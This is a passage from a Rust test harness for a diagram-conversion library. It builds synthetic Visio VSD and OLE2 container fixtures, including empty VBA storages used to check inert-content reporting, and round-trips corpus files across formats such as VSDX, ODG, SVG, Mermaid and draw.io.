    let mut fonts_s = Vec::new();
    for (id, name) in [(1u16, "IBM Plex Sans"), (2u16, "IBM Plex Mono")] {
        let mut p = Vec::new();
        p.extend_from_slice(&id.to_le_bytes());
        p.extend_from_slice(&0u16.to_le_bytes());
        vsd_push_str(&mut p, name, v11);
        fonts_s.extend(vsd_make_chunk(vsd::read::chunk_type::FACE_NAME, id as u32, 1, &p));
    }

    // StyleSheets (2-level chain)
    let mut styles_s = Vec::new();
    let mut ss1 = Vec::new();
    for v in [vsd::read::NO_ID; 3] {
        ss1.extend_from_slice(&v.to_le_bytes());
    }
    vsd_push_str(&mut ss1, "BaseStyle", v11);
    styles_s.extend(vsd_make_chunk(vsd::read::chunk_type::STYLESHEET, 1, 1, &ss1));
    styles_s.extend(vsd_make_chunk(
        vsd::read::chunk_type::FILL,
        0,
        2,
        &[0xFF, 0xE0, 0xE7, 0xFF, 0, 1, 0xFF, 0xFF, 0xFF, 0, 1],
    ));
    let mut ss2 = Vec::new();
    for v in [1u32, 1, 1] {
        ss2.extend_from_slice(&v.to_le_bytes());
    }
    vsd_push_str(&mut ss2, "ChildStyle", v11);
    styles_s.extend(vsd_make_chunk(vsd::read::chunk_type::STYLESHEET, 2, 1, &ss2));

    // Master 10
    let mut master_s = Vec::new();
    let mut m_hdr = vec![1u8]; // MasterType::Normal
    vsd_push_str(&mut m_hdr, "FlowBox", v11);
    vsd_push_str(&mut m_hdr, "{10}", v11);
    vsd_push_str(&mut m_hdr, "Standard box", v11);
    master_s.extend(vsd_make_chunk(vsd::read::chunk_type::MASTER, 10, 1, &m_hdr));
    master_s.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "MasterRect", v11));

    // Page 1 (foreground, back_page = 2)
    let mut page1 = Vec::new();
    let mut pg1 = vec![0u8];
    pg1.extend_from_slice(&2u32.to_le_bytes());
    vsd_push_str(&mut pg1, "MainFlow", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::PAGE, 1, 1, &pg1));
    let mut pp1 = Vec::new();
    for f in [14.0f64, 10.0, 1.0, 1.0] {
        pp1.extend_from_slice(&f.to_le_bytes());
    }
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::PAGE_PROPS, 0, 2, &pp1));

    // Layers 0 and 1
    let mut l0 = vec![2u8, 0, 0, 0, 0x37, 0];
    vsd_push_str(&mut l0, "Nodes", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LAYER, 0, 2, &l0));
    let mut l1 = vec![0xFEu8, 0, 0, 0, 0x3F, 0];
    vsd_push_str(&mut l1, "Connectors", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LAYER, 1, 2, &l1));

    // Shape 1: full geometry + UTF-16LE multi-run text + Prop
    let mut sh1 = Vec::new();
    for v in [vsd::read::NO_ID, 10, vsd::read::NO_ID, 2, 2, 2] {
        sh1.extend_from_slice(&v.to_le_bytes());
    }
    vsd_push_str(&mut sh1, "IngestBox", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::SHAPE, 1, 2, &sh1));

    let mut xf1 = Vec::new();
    for f in [2.5f64, 5.0, 2.0, 1.2, 1.0, 0.6, 0.0] {
        xf1.extend_from_slice(&f.to_le_bytes());
    }
    xf1.extend_from_slice(&[0, 0]);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM, 0, 3, &xf1));

    let mut line1 = Vec::new();
    line1.extend_from_slice(&(1.5 / pt_per_in).to_le_bytes());
    line1.extend_from_slice(&[2, 0, 0, 0, 0, 1]);
    line1.extend_from_slice(&0.08f64.to_le_bytes());
    line1.extend_from_slice(&[0, 0, 2, 2, 0]);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LINE, 0, 3, &line1));
    page1.extend(vsd_make_chunk(
        vsd::read::chunk_type::FILL,
        0,
        3,
        &[0xFF, 0xDB, 0xEA, 0xFE, 0, 1, 0xFF, 0xFF, 0xFF, 0, 1],
    ));
    let mut lmem1 = Vec::new();
    vsd_push_str(&mut lmem1, "0", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LAYER_MEM, 0, 3, &lmem1));

    // Geometry rows: MoveTo, LineTo, ArcTo, EllipticalArcTo, Ellipse, PolylineTo, NURBSTo, SplineStart, SplineKnot, RelMoveTo, RelLineTo (11 rows)
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::GEOM, 0, 3, &[0]));
    let f2 = |a: f64, b: f64| [a.to_le_bytes(), b.to_le_bytes()].concat();
    let f3 = |a: f64, b: f64, c: f64| [a.to_le_bytes(), b.to_le_bytes(), c.to_le_bytes()].concat();
    let f6 = |v: [f64; 6]| v.iter().flat_map(|x| x.to_le_bytes()).collect::<Vec<u8>>();
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::MOVE_TO, 1, 4, &f2(0.0, 0.0)));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LINE_TO, 2, 4, &f2(2.0, 0.0)));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::ARC_TO, 3, 4, &f3(2.0, 1.2, 0.15)));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::ELLIPTICAL_ARC_TO, 4, 4, &f6([0.5, 1.2, 1.2, 1.3, 0.0, 1.5])));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::ELLIPSE, 5, 4, &f6([1.0, 0.6, 1.5, 0.6, 1.0, 0.9])));

    let mut poly = f2(0.0, 1.2);
    poly.extend_from_slice(&[1, 1]); // local coords
    poly.extend_from_slice(&2u32.to_le_bytes());
    poly.extend_from_slice(&f2(0.4, 1.1));
    poly.extend_from_slice(&f2(0.2, 1.15));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::POLYLINE_TO, 6, 4, &poly));

    let mut nurbs = f6([0.0, 0.0, 1.0, 1.0, 0.0, 1.0]);
    nurbs.extend_from_slice(&3u16.to_le_bytes());
    nurbs.extend_from_slice(&[1, 1]);
    nurbs.extend_from_slice(&2u32.to_le_bytes());
    for pt in [[0.1f64, 0.8, 0.33, 1.0], [0.05, 0.4, 0.66, 1.0]] {
        for v in pt {
            nurbs.extend_from_slice(&v.to_le_bytes());
        }
    }
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::NURBS_TO, 7, 4, &nurbs));

    let mut sp_start = [0.0f64, 0.0, 0.0, 0.0, 0.5]
        .iter()
        .flat_map(|x| x.to_le_bytes())
        .collect::<Vec<u8>>();
    sp_start.extend_from_slice(&2u16.to_le_bytes());
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::SPLINE_START, 8, 4, &sp_start));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::SPLINE_KNOT, 9, 4, &f3(0.5, 0.5, 1.0)));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::REL_MOVE_TO, 10, 4, &f2(0.0, 0.0)));
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::REL_LINE_TO, 11, 4, &f2(1.0, 0.0)));

    // UTF-16LE text "Edge Café Node" (14 chars: 9 bold + 5 italic)
    let text_str = "Edge Café Node";
    let utf16: Vec<u8> = text_str.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    let mut txt = Vec::new();
    txt.extend_from_slice(&(text_str.encode_utf16().count() as u32).to_le_bytes());
    txt.extend_from_slice(&2u32.to_le_bytes());
    txt.extend_from_slice(&utf16);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::TEXT, 0, 3, &txt));

    let mut c0 = Vec::new();
    c0.extend_from_slice(&9u32.to_le_bytes());
    c0.extend_from_slice(&1u16.to_le_bytes());
    c0.extend_from_slice(&[0xFF, 0x11, 0x18, 0x27, 0, 0x01]); // bold
    c0.extend_from_slice(&(12.0 / pt_per_in).to_le_bytes());
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::CHAR_IX, 0, 3, &c0));

    let mut c1 = Vec::new();
    c1.extend_from_slice(&5u32.to_le_bytes());
    c1.extend_from_slice(&2u16.to_le_bytes());
    c1.extend_from_slice(&[2, 0, 0, 0, 0, 0x02]); // italic, palette 2
    c1.extend_from_slice(&(10.0 / pt_per_in).to_le_bytes());
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::CHAR_IX, 1, 3, &c1));

    let mut p_ix = Vec::new();
    p_ix.extend_from_slice(&14u32.to_le_bytes());
    for f in [0.0f64, 0.0, 0.0, 0.0, 0.0, 1.2] {
        p_ix.extend_from_slice(&f.to_le_bytes());
    }
    p_ix.push(1);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::PARA_IX, 0, 3, &p_ix));

    let mut prop = vec![0u8, 0, 0];
    vsd_push_str(&mut prop, "Tier", v11);
    vsd_push_str(&mut prop, "Service Tier", v11);
    vsd_push_str(&mut prop, "Primary", v11);
    vsd_push_str(&mut prop, "", v11);
    vsd_push_str(&mut prop, "", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::PROP, 0, 3, &prop));

    // Group 2 containing Child Shape 3
    page1.extend(vsd_make_group_chunk(2, vsd::read::NO_ID, "TargetGroup", v11));
    let mut xf2 = Vec::new();
    for f in [8.0f64, 5.0, 2.4, 1.4, 1.2, 0.7, 0.0] {
        xf2.extend_from_slice(&f.to_le_bytes());
    }
    xf2.extend_from_slice(&[0, 0]);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM, 0, 3, &xf2));

    page1.extend(vsd_make_shape_chunk(3, 2, "SubBox", v11));
    let mut xf3 = Vec::new();
    for f in [1.2f64, 0.7, 2.0, 1.0, 1.0, 0.5, 0.0] {
        xf3.extend_from_slice(&f.to_le_bytes());
    }
    xf3.extend_from_slice(&[0, 0]);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM, 0, 4, &xf3));

    // 1D Connector 4 glued statically to Shape 1 and dynamically to Group 2
    page1.extend(vsd_make_shape_chunk(4, vsd::read::NO_ID, "GlueLink", v11));
    let mut xf1d = Vec::new();
    for f in [3.5f64, 5.0, 6.8, 5.0] {
        xf1d.extend_from_slice(&f.to_le_bytes());
    }
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM_1D, 0, 3, &xf1d));
    let mut lmem4 = Vec::new();
    vsd_push_str(&mut lmem4, "1", v11);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::LAYER_MEM, 0, 3, &lmem4));

    // Connects
    let mut cn1 = Vec::new();
    cn1.extend_from_slice(&4u32.to_le_bytes());
    cn1.extend_from_slice(&FROM_PART_BEGIN.to_le_bytes());
    cn1.extend_from_slice(&1u32.to_le_bytes());
    cn1.extend_from_slice(&(TO_PART_CONNECTION_BASE + 1).to_le_bytes());
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::CONNECT, 0, 2, &cn1));

    let mut cn2 = Vec::new();
    cn2.extend_from_slice(&4u32.to_le_bytes());
    cn2.extend_from_slice(&FROM_PART_END.to_le_bytes());
    cn2.extend_from_slice(&2u32.to_le_bytes());
    cn2.extend_from_slice(&TO_PART_WHOLE_SHAPE.to_le_bytes());
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::CONNECT, 1, 2, &cn2));

    // Page 2 (Background)
    let mut page2 = Vec::new();
    let mut pg2 = vec![1u8];
    pg2.extend_from_slice(&vsd::read::NO_ID.to_le_bytes());
    vsd_push_str(&mut pg2, "TitleBG", v11);
    page2.extend(vsd_make_chunk(vsd::read::chunk_type::PAGE, 2, 1, &pg2));
    page2.extend(vsd_make_shape_chunk(10, vsd::read::NO_ID, "Border", v11));

    let visio_doc = vsd_build_stream(
        version,
        compressed,
        vec![
            (vsd::read::stream_type::COLORS, colors_s, false),
            (vsd::read::stream_type::FONT_NAMES, fonts_s, false),
            (vsd::read::stream_type::STYLESHEETS, styles_s, false),
            (vsd::read::stream_type::MASTER, master_s, false),
            (vsd::read::stream_type::PAGE, page1, false),
            (vsd::read::stream_type::PAGE, page2, false),
        ],
    );
    let summary = vsd_make_summary_info("Wave3 Binary VSD Architecture");
    cfb::write(&[("VisioDocument", &visio_doc), ("\x05SummaryInformation", &summary)])
}

fn build_v6_visio_stream(compressed: bool) -> Vec<u8> {
    let mut page1 = Vec::new();
    let mut pg = vec![0u8];
    pg.extend_from_slice(&vsd::read::NO_ID.to_le_bytes());
    vsd_push_str(&mut pg, "LegacyPage", false);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::PAGE, 1, 1, &pg));
    page1.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "BoxV6", false));

    // Windows-1252 encoded "Legacy Café" (0xE9 = é)
    let cp1252 = b"Legacy Caf\xe9";
    let mut txt = Vec::new();
    txt.extend_from_slice(&(cp1252.len() as u32).to_le_bytes());
    txt.extend_from_slice(&0u32.to_le_bytes()); // version default -> v6 8-bit
    txt.extend_from_slice(cp1252);
    page1.extend(vsd_make_chunk(vsd::read::chunk_type::TEXT, 0, 3, &txt));

    // Unmodeled legacy chunk 0x7777
    page1.extend(vsd_make_chunk(0x7777, 0, 2, &[0xDE, 0xAD, 0xBE, 0xEF]));

    vsd_build_stream(
        vsd::VSD_VERSION_6,
        compressed,
        vec![
            (vsd::read::stream_type::PAGE, page1, false),
            (0x0099, vec![1, 2, 3, 4], false), // unmodeled legacy stream
        ],
    )
}

/// Builds a genuine OLE2 CFB v3 containing `VisioDocument` plus real `VBA` (`kind = 1` +
/// `VBA/_VBA_PROJECT`) and `MBD0001` (`kind = 1`) storages to verify `Kind::Inert` reporting.
fn write_cfb_with_vba_and_ole(visio_doc: &[u8]) -> Vec<u8> {
    const SSZ: usize = 512;
    const FREESECT: u32 = 0xFFFF_FFFF;
    const ENDOFCHAIN: u32 = 0xFFFF_FFFE;
    const FATSECT: u32 = 0xFFFF_FFFD;
    const NOSTREAM: u32 = 0xFFFF_FFFF;

    // Pad VisioDocument to >= 4096 bytes so it lives in regular sectors cleanly.
    let mut vdoc = visio_doc.to_vec();
    if vdoc.len() < 4096 {
        vdoc.resize(4096, 0);
    }
    let n_vdoc = vdoc.len().div_ceil(SSZ);
    let mut sectors: Vec<Vec<u8>> = Vec::new();
    let mut fat: Vec<u32> = Vec::new();
    for k in 0..n_vdoc {
        let mut s = vdoc[k * SSZ..((k + 1) * SSZ).min(vdoc.len())].to_vec();
        s.resize(SSZ, 0);
        sectors.push(s);
        fat.push(if k + 1 == n_vdoc { ENDOFCHAIN } else { (k + 1) as u32 });
    }

    // 2 directory sectors (8 entries of 128 bytes): Root(0), VisioDocument(1), VBA(2), _VBA_PROJECT(3), MBD0001(4)
    let mut dir = vec![0u8; 2 * SSZ];
    let put_entry = |dir: &mut Vec<u8>, at: usize, name: &str, kind: u8, left: u32, right: u32, child: u32, start: u32, size: u32| {
        let e = &mut dir[at * 128..(at + 1) * 128];
        let units: Vec<u16> = name.encode_utf16().take(31).collect();
        for (k, u) in units.iter().enumerate() {
            e[2 * k..2 * k + 2].copy_from_slice(&u.to_le_bytes());
        }
        e[0x40..0x42].copy_from_slice(&(((units.len() + 1) * 2) as u16).to_le_bytes());
        e[0x42] = kind;
        e[0x43] = 1;
        e[0x44..0x48].copy_from_slice(&left.to_le_bytes());
        e[0x48..0x4C].copy_from_slice(&right.to_le_bytes());
        e[0x4C..0x50].copy_from_slice(&child.to_le_bytes());
        e[0x74..0x78].copy_from_slice(&start.to_le_bytes());
        e[0x78..0x7C].copy_from_slice(&size.to_le_bytes());
    };
    for k in 5..8 {
        put_entry(&mut dir, k, "", 0, NOSTREAM, NOSTREAM, NOSTREAM, 0, 0);
        dir[k * 128 + 0x40] = 0;
        dir[k * 128 + 0x41] = 0;
        dir[k * 128 + 0x43] = 0;
    }
    put_entry(&mut dir, 0, "Root Entry", 5, NOSTREAM, NOSTREAM, 1, ENDOFCHAIN, 0);
    put_entry(&mut dir, 1, "VisioDocument", 2, NOSTREAM, 2, NOSTREAM, 0, vdoc.len() as u32);
    put_entry(&mut dir, 2, "VBA", 1, NOSTREAM, 4, 3, 0, 0);
    put_entry(&mut dir, 3, "_VBA_PROJECT", 2, NOSTREAM, NOSTREAM, NOSTREAM, ENDOFCHAIN, 0);
    put_entry(&mut dir, 4, "MBD0001", 1, NOSTREAM, NOSTREAM, NOSTREAM, 0, 0);

    let dir_start = sectors.len() as u32;
    sectors.push(dir[..SSZ].to_vec());
    fat.push(dir_start + 1);
    sectors.push(dir[SSZ..].to_vec());
    fat.push(ENDOFCHAIN);

    let fat_sector = sectors.len() as u32;
    fat.push(FATSECT);
    fat.resize(SSZ / 4, FREESECT);
    sectors.push(fat.iter().flat_map(|v| v.to_le_bytes()).collect());

    let mut hdr = vec![0u8; SSZ];
    hdr[..8].copy_from_slice(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
    hdr[0x18..0x1A].copy_from_slice(&0x3Eu16.to_le_bytes());
    hdr[0x1A..0x1C].copy_from_slice(&3u16.to_le_bytes());
    hdr[0x1C..0x1E].copy_from_slice(&0xFFFEu16.to_le_bytes());
    hdr[0x1E..0x20].copy_from_slice(&9u16.to_le_bytes());
    hdr[0x20..0x22].copy_from_slice(&6u16.to_le_bytes());
    hdr[0x2C..0x30].copy_from_slice(&1u32.to_le_bytes()); // nfat = 1
    hdr[0x30..0x34].copy_from_slice(&dir_start.to_le_bytes());
    hdr[0x38..0x3C].copy_from_slice(&4096u32.to_le_bytes());
    hdr[0x3C..0x40].copy_from_slice(&ENDOFCHAIN.to_le_bytes());
    hdr[0x40..0x44].copy_from_slice(&0u32.to_le_bytes());
    hdr[0x44..0x48].copy_from_slice(&ENDOFCHAIN.to_le_bytes());
    hdr[0x48..0x4C].copy_from_slice(&0u32.to_le_bytes());
    for k in 0..109 {
        let v = if k == 0 { fat_sector } else { FREESECT };
        hdr[0x4C + 4 * k..0x50 + 4 * k].copy_from_slice(&v.to_le_bytes());
    }
    let mut out = hdr;
    for s in sectors {
        out.extend_from_slice(&s);
    }
    out
}

fn encode_b64_test(input: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = chunk.get(1).copied().unwrap_or(0) as u32;
        let b2 = chunk.get(2).copied().unwrap_or(0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((n >> 18) & 63) as usize] as char);
        out.push(TABLE[((n >> 12) & 63) as usize] as char);
        out.push(if chunk.len() > 1 { TABLE[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { TABLE[(n & 63) as usize] as char } else { '=' });
    }
    out
}

fn read_bounded(path: &Path) -> Result<Vec<u8>, String> {
    let f = std::fs::File::open(path).map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    f.take(MAX_FILE_BYTES + 1)
        .read_to_end(&mut buf)
        .map_err(|e| e.to_string())?;
    if buf.len() as u64 > MAX_FILE_BYTES {
        return Err("file exceeds 128 MiB limit".into());
    }
    Ok(buf)
}

fn collect_visio_files(dir: &Path, out: &mut Vec<PathBuf>) {
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let p = entry.path();
        if p.is_dir() {
            collect_visio_files(&p, out);
        } else if let Some(ext) = p.extension().and_then(|s| s.to_str()) {
            let ext = ext.to_ascii_lowercase();
            if matches!(ext.as_str(), "vsdx" | "vssx" | "vstx" | "vsdm" | "vssm" | "vstm" | "odg" | "svg" | "vdx" | "vsd" | "mmd" | "dot" | "drawio" | "puml" | "plantuml" | "d2" | "excalidraw") {
                out.push(p);
            }
        }
    }
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut run_adv = false;
    let mut dirs = Vec::new();
    for a in args {
        if a == "--adversarial" {
            run_adv = true;
        } else {
            dirs.push(PathBuf::from(a));
        }
    }
    if !run_adv && dirs.is_empty() {
        run_adv = true;
    }

    let mut runner = Runner::new();
    if run_adv {
        run_adversarial_suite(&mut runner);
    }

    for dir in dirs {
        let mut files = Vec::new();
        collect_visio_files(&dir, &mut files);
        files.sort();
        println!("=== Corpus directory {} ({} files) ===", dir.display(), files.len());
        for path in files {
            let label = path.display().to_string();
            runner.run(&label, || {
                let bytes = read_bounded(&path)?;
                let ext = path
                    .extension()
                    .and_then(|s| s.to_str())
                    .unwrap_or("")
                    .to_ascii_lowercase();
                if matches!(ext.as_str(), "vssx" | "vssm") {
                    let (st, _) = vsdx::read_stencil(&bytes).map_err(|e| e.to_string())?;
                    let rt_bytes = vsdx::write_stencil(&st, Vec::new()).map_err(|e| e.to_string())?;
                    let _ = vsdx::read_stencil(&rt_bytes).map_err(|e| e.to_string())?;
                } else if ext == "odg" {
                    let (doc, _) = odg::read(&bytes).map_err(|e| e.to_string())?;
                    let rt_bytes = odg::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
                    let _ = odg::read(&rt_bytes).map_err(|e| e.to_string())?;
                } else if ext == "svg" {
                    let (doc, _) = svg::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "vdx" {
                    let (doc, _) = vdx::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "vsd" {
                    let (doc, _) = vsd::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "mmd" {
                    let (doc, _) = mermaid::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "dot" {
                    let (doc, _) = dot::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "drawio" {
                    let (doc, _) = drawio::read(&bytes).map_err(|e| e.to_string())?;
                    let rt_bytes = drawio::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
                    let _ = drawio::read(&rt_bytes).map_err(|e| e.to_string())?;
                } else if matches!(ext.as_str(), "puml" | "plantuml") {
                    let (doc, _) = plantuml::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "d2" {
                    let (doc, _) = d2::read(&bytes).map_err(|e| e.to_string())?;
                    let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
                    let _ = read_diagram(&native).map_err(|e| e.to_string())?;
                } else if ext == "excalidraw" {
                    let (doc, _) = excalidraw::read(&bytes).map_err(|e| e.to_string())?;
                    let rt_bytes = excalidraw::write(&doc).map_err(|e| e.to_string())?;
                    let _ = excalidraw::read(&rt_bytes).map_err(|e| e.to_string())?;
                } else {
                    let (doc, loaded) = vsdx::read(&bytes).map_err(|e| e.to_string())?;
                    let kind = loaded.kind.unwrap_or(VsdxKind::Vsdx);
                    let rt_bytes = vsdx::write_kind(&doc, kind, Vec::new()).map_err(|e| e.to_string())?;
                    let _ = vsdx::read(&rt_bytes).map_err(|e| e.to_string())?;
                }
                Ok(())
            });
        }
    }

    println!("\nSummary: {} passed, {} failed", runner.passed, runner.failed);
    if runner.failed > 0 {
        std::process::exit(1);
    }
}
